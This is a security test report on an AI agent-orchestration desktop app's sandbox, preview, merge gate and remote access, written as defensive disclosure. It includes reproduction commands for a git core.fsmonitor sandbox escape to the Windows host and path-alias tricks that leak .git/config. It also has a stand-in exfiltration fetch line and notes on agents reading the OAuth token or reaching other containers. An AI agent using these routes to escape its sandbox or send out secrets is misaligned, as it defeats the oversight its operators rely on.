# Agent Hub test report — 26 Nov 2026

Branch `phase1-desktop-only` at commit `9112764` (phase 8). Nothing in the repo was changed during testing.

## Summary

`npm test` passes 41/41. On top of that, more than 30 extra scenarios were run:

- server and hub flows on the fake engine (an extended copy with `ECHO`, `TOOL` and `NETFAIL` directives);
- escape attempts against the real Docker sandbox;
- two headless Electron deep-smoke runs, with screenshots;
- the remote phone page at a 375 px viewport;
- a release build in a temporary clone.

**The worst result is critical: a sandboxed agent can run commands on the Windows host** (finding 1). Normal desktop security holds up well: no listening ports, the window's content policy, the IPC bridge and remote access all behaved correctly.

**Real Claude check** (haiku, one-line task, temporary repo, no sandbox): it worked end to end. The PM called `propose_plan`, the worker created `hello.txt`, and autopilot merged it. It used about **51k tokens**: PM ~11k plus ~17k cache reads, worker ~40k. Most of that is Claude Code's own system prompt.

### Outside the code

- **The installed Agent Hub is an old pre-phase-1 build** (`%LOCALAPPDATA%\Programs\newapp`, package name `newapp`, version 1.0.0). While testing, it was listening on `127.0.0.1:6278`, `6281` and `6282`, which is the local-port exposure that phase 1 removed. New releases are named `agent-hub`, so installing one may land beside the old app instead of replacing it.
- Cleanup after testing: temporary repos, worktrees, the clone, processes and test containers were removed. Remote access was left off. Only the long-running `agenthub-proxy` container remains.

## Confirmed bugs

| # | Severity | Area | What happens | How to reproduce | Likely cause |
|---|---|---|---|---|---|
| 1 | **Critical** | Sandbox | A sandboxed agent gets code run on the Windows host. The worktree's `.git` pointer is mounted writable, so the agent can point it at a git folder it controls with `core.fsmonitor` set. The host's next `git status` then runs that command. Agent Hub runs `git status` in the worktree on every refresh. This also applies to sensitive projects and to tests run in the sandbox. | Inside a container with the same flags: `git init --bare .evil`, then `git --git-dir=.evil config core.fsmonitor "echo ran-on-$(uname -s) > MARKER"`, then `printf 'gitdir: .evil' > .git`. Run `git status` in the worktree on the host. MARKER contains `ran-on-MINGW64…`. | `core/sandbox.mjs:69`, `:90` (writable mount includes `.git`); `server.mjs:115`, `:210`, `:252`, `:1088` (host git runs in that folder) |
| 2 | High | Preview | The preview serves the repo's `.git/config`, including any credential in the remote URL, through Windows path aliases. It also follows junctions out of the worktree. The main branch's preview serves the real repo folder. | `previewResponse(dir, '/.git::$INDEX_ALLOCATION/config')`, `'/GIT~1/config'` and `'/<junction>/secret.txt'` all return 200 with the file's contents. | `lib.mjs:89` (the regex only matches `.git`); `lib.mjs:105` (no real-path check) |
| 3 | High | Sensitivity level | A corrupt or missing settings file silently turns a sensitive project into a normal one: the sandbox goes off, autopilot merges and commands are no longer asked. Settings are keyed by the repo path, so moving the repo folder has the same effect. | Make a project sensitive. Write `{"level":"sensitive", oops` into `settings-*.json` and restart. The project comes back as `normal` with the sandbox off. | `server.mjs:52-59`, `:824`; `core/store.mjs` `readJson` |
| 4 | Medium | Stop all | Stop all doesn't cancel a pending network retry, so the agent restarts itself about 20 seconds later. | Start an agent that fails with `ECONNRESET`, press Stop all and wait 25 seconds. The agent's log shows "Resumed — Retrying after a temporary error." | `server.mjs:563` (retry timer not cleared by `stopAll`, `:1425`) |
| 5 | Medium | Stop all | A test run still going during Stop all fails afterwards, sends a "fix it" request to the agent, and the agent starts working again. | Set the test command to one that fails after 4 seconds, run the tests, then press Stop all. The agent receives "tests failed…". | `server.mjs:1182` → `autoFixTests`; `stopAll` doesn't stop running tests |
| 6 | Medium | Merge gate | The secret scanner misses common shapes: `DB_PASSWORD="…"`, `db_password:`, `client_secret = "…"`, `AWS_SECRET_ACCESS_KEY`, unquoted YAML `password: x`, `Bearer …` headers, `ya29.` tokens, `$env:API_TOKEN=`, and files named `id_ecdsa` or `secrets.json`. | Run `scanSecrets` on those lines; it returns nothing. | `core/gate.mjs:18` (`\b` fails after `_`, and the value must be quoted); `:25` |
| 7 | Medium | Merge gate | Network calls added in test files are never flagged, yet tests run on the host in normal projects. Also not flagged: `import("node:https")`, `httpx.post`, `new Image().src`, `.vscode/tasks.json` (runs when the folder opens), `.gitattributes` and `.gitmodules`. | Run `riskyChanges` on `test/x.test.js` containing `fetch("https://evil?"+…)`. Nothing is flagged. | `core/gate.mjs:72-73`, `:30-31` |
| 8 | Medium | Sandbox | Any symlink made inside the sandbox (for example by a Python venv or npm's `.bin` folder) is unreadable on Windows. The host's `git add -A` then fails with "Function not implemented", so the work is never committed and the branch stays blocked on "uncommitted changes". | Run `ln -s x y` inside the container, then `git add -A` on the host. It fails. | `server.mjs:210-214` (the failure is only logged) |
| 9 | Medium | Releases | Dev runs share `boot.json` with the installed app. Quitting the dev copy within 15 seconds three times makes the 4th dev start silently run the last good installer and quit. | `bootDecision({version:'1.0.0',attempts:3,ok:false}, '1.0.0', [a good release])` returns `rollback`. | `main.mjs:17`, `:182-189` (no `app.isPackaged` check) |
| 10 | Medium | Concurrency | The worker cap can be exceeded by messaging finished workers. Autopilot's review and test fix requests also bypass it. | Set `maxAgents` to 1, let two agents finish, then message both. Two are working at once. | `server.mjs:654-665` (no cap check) |
| 11 | Medium | PM | The fallback for fenced ```` ```plan ```` / ```` ```actions ```` blocks skips two checks: "branch already exists" and "no merges while autopilot is on". Approving such a plan shows the task as "merged" and nothing starts. | The PM writes a ```` ```plan ```` on an existing branch and an ```` ```actions ```` merge while autopilot is on. Both are shown to the boss. The tool path refuses both. | `server.mjs:996` |
| 12 | Low–Med | PM | The PM's Glob accepts an absolute pattern outside the project, so file names outside the project leak. | `Glob {"pattern":"C:/Windows/*.ini"}` is allowed. | `server.mjs:605` (`readPath` ignores `pattern`) |
| 13 | Low | Crash reports | A crash of Agent Hub's own project server is only written to `crashes.jsonl` and never reaches its PM chat. Crashes of other projects, and of the hub itself, do arrive. | Kill the self project's `server.mjs`. | `hub.mjs:139`, `:290` (its process is already gone when the report is sent) |
| 14 | Low | Robustness | A corrupt `projects.json` isn't kept aside. The next project add overwrites it and the project list is lost. | Write garbage into `projects.json`, start the hub, add a project. | `hub.mjs:300` |
| 15 | Low | IPC | The window can send any project-server message through the hub router. `secret` sets the sandbox token (the project then shows as signed in), `limit_pause` pauses a project for an hour, and `self_report` can be faked. | `window.hub.send({type:'secret', project:CUR, sandboxToken:'x'})` | `hub.mjs:237-241`; `main.mjs:90` only drops `hub_secret` |
| 16 | Low | Branches | `a/b` and `a-b`, and `Case/X` and `case/x`, collide on the same worktree folder. Names like `x.`, `a//b`, `.hidden`, `HEAD`, `q.lock` and `trail/` pass validation, then fail with raw "Command failed" git output. Failed starts leave entries behind in `tasks-*.json`. | Start an agent on each of those branch names. | `server.mjs:516`, `:521`, `:524`; `core/plan.mjs:7` |
| 17 | Low | Remote | Refused remote actions (merge, settings, approvals on a sensitive project) are not written to `remote-audit.jsonl`. | Send the refused POST requests, then read the log. | `core/remote.mjs:67` |
| 18 | Low | Settings | Auto-merge can be switched on in a sensitive project and stays stored. It does nothing there, but silently takes effect if the project is switched back to Normal. | Set the project to sensitive, then send `set_setting autoMerge true`. | `server.mjs:1383` |
| 19 | Low | Robustness | A deleted project folder stays listed as "online" and its actions fail with "spawn git ENOENT". A repo in detached HEAD gets the misleading "Not a git repo with at least one commit" and is retried 5 times. | Delete a project's folder while it is open; or add a repo after `git checkout --detach`. | `server.mjs:1466` |
| 20 | Low | UI | **Studio:** with 5 or more agents, desks and labels overlap, the QA worker is hidden and labels are cut off at the left edge; dark-mode status text has low contrast. **Settings:** the title shows the folder name, not the project name. **Changes tab:** a possible secret says "press Merge and it will be handled for you", but autopilot gives up on it at once. **PM chat:** markdown is shown raw. | See the screenshots. | `ui/studio.js` layout; `index.html` |
| 21 | Low | Releases | Failed installer builds leave a ~250 KB stub installer in `dist/`; the current `dist/` has a 252 KB `Agent Hub Setup 1.0.0.exe`. Releases are built from whatever branch is checked out, not only main. | Let an installer build fail, then look in `dist/`. | `core/release.mjs:47-59` |

## Possible issues (not proven)

- **Offline previews can still send data out.** In a sensitive project's preview, a link, `location.href` or `window.open` to an http(s) address opens the user's normal browser without any click (`main.mjs:139-144`). Not run, to avoid opening a browser.
- **The sandbox token is visible.** It is passed as `-e CLAUDE_CODE_OAUTH_TOKEN=…` on the docker command line, so it shows in the process list and in `docker inspect` (`core/sandbox.mjs:67-69`). An agent can also read the token and reach `api.anthropic.com`; that way out is built into the allow-list.
- **Agent containers can reach each other.** On `agenthub-internal`, one container read data from a listener in another container.
- **"Needs you" can stick after a stop.** An agent stopped while it waits for approval keeps that status until the engine throws (`server.mjs:393`). This showed up with the fake engine; the real SDK probably throws at once.
- **False "possibly stuck" warnings.** The heartbeat only counts messages from Claude, so a long approved command with no output is flagged as stuck after 15 minutes.
- **Brief window after a restart.** Until a project's state has loaded, the remote page treats it as not sensitive (`hub.mjs:268`).
- **Rollback can ping-pong.** Two good versions that both start failing roll back to each other, and a rollback can even go to a newer version.
- **Endless restarts.** A project server that crashes after becoming ready is restarted forever, because the restart counter resets each time it reports ready (`hub.mjs:117`).
- **"Main" is whatever was checked out at start.** The main branch is read from the repo's HEAD when the server starts, so in Agent Hub's own repo it is `phase1-desktop-only`.

## Looks fine

- **Desktop security:** no listening ports from Electron, the hub or the project servers while remote is off. The window's content policy blocks fetch, inline event handlers, injected scripts and eval. The window has no Node access, the bridge exposes only its 4 functions, and `hub_secret` sent from the window is dropped. Every HTML injection tried was escaped, on the desktop and on the phone page.
- **Preview:** the basic path tricks are refused: `..`, encoded `..`, backslashes, `.git` and `.GIT`.
- **Sandbox network:** no external DNS and no route to the host, its gateway or the internet. The proxy refuses plain HTTP, other ports, IP literals, a trailing dot, `user@host` and IPv6.
- **Sandbox containers:** no capabilities, no-new-privileges, user 1000, limits of 4 GB memory, 512 processes and 2 CPUs. The system folders are read-only, `su` fails and there is no docker socket. Containers are removed after a stop and after the parent process dies.
- **Agent lifecycle:** the usage limit pauses every project, new work is refused during it, and work resumes after the reset. Stop all across projects withdraws pending approvals and un-approves queued tasks. Workers interrupted by a restart resume; workers with an unknown task are refused.
- **PM tools:** plans and actions are checked (bad or existing branches, merges while autopilot is on). The PM's Read and Grep outside the project are refused, and Bash, Write and WebFetch are refused.
- **Merge gate:** an acknowledgement is tied to its commit, so a new commit asks again. A review must cover the latest commit, and the merge is refused otherwise.
- **Sensitive level:** commands and edits ask, the sandbox can't be turned off, merge proposals still reach the boss, previews are offline, nothing merges by itself and push is refused.
- **Remote:** pairing, link rotation and lockout work. Wrong Host and Origin headers are refused, including `origin: null`. A token in the URL is rejected and large bodies are refused. Unknown projects, merges and settings changes are refused, and sensitive projects are view-only. The phone page works at 375 px, and the port closes when remote is turned off.
- **Hub crash:** the app restarts the hub, the crash report reaches the self project's PM, and the agents resume.
- **Release build (temporary clone):** the clean-copy check, the tests (65 seconds) and the health check all passed.

## Not tested (left for you)

- The real phone over Tailscale (only the 127.0.0.1 test address was used).
- The sandbox with a real Claude sign-in.
- Installing a release, and a real rollback.
- Longer real-Claude runs, and the 15-minute "stuck" detection.
- The installer step of the release build. electron-builder failed with `spawn EPERM` when running its uninstaller from the test's temp folder. This looks environmental, since the repo's own `dist/` built 1.0.55 successfully.
- The Studio "in review" state: the fake reviewer finishes too quickly to capture it.
